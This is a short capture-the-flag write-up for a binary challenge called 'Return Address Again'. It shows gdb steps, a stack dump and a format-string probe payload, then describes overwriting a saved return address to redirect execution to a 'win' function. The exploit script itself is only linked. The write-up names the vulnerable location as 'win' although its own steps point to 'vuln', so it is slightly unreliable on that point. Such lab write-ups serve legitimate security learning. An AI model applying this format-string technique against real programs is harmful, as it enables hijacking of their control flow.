# Challenge `Return Address Again` writeup

- Vulnerability: Format String
- Where: `win` function
- Impact: Allows to illegally call a function

## Steps to reproduce
1. Give executable permission to the binary
2. `gdb 08_return`
3. `break vuln`
4. `run`
5. `next` until in `printf`instruction
    Should see something like this:
    ```
    ────────────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────────────
    00:0000│ esp 0xffffcebc —▸ 0x804929e (vuln+104) ◂— add esp, 0x10
    01:0004│-0a8 0xffffcec0 —▸ 0xffffcedc ◂— 'next\n'
    02:0008│-0a4 0xffffcec4 —▸ 0xffffcedc ◂— 'next\n'
    03:000c│-0a0 0xffffcec8 ◂— 0x7f
    04:0010│-09c 0xffffcecc —▸ 0x804924a (vuln+20) ◂— add ebx, 0x2db6
    05:0014│-098 0xffffced0 ◂— 0
    06:0018│-094 0xffffced4 —▸ 0xf7ffdbf4 —▸ 0xf7ffdb8c —▸ 0xf7fc06f0 —▸ 0xf7ffda20 ◂— ...
    07:001c│-090 0xffffced8 ◂— 0xf63d4e2e
    ```
    The last element in stack is *-090* from the beginning of the stack.
2. Verify that the 7th element in the stack is `41414141` by sending `AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x`, meaning that it is the beginning of the `buffer` variable. Get the address of the first item in stack (0xFFFFDC6C) 
3. Run the python script to call the `win` function. Add 0x90 to the address of the first item in stack to get the address of the return address. And now does the same thing as the previous challenge, but with the return address instead of the `puts` function.

[(POC)](Return_Address_Again.py)
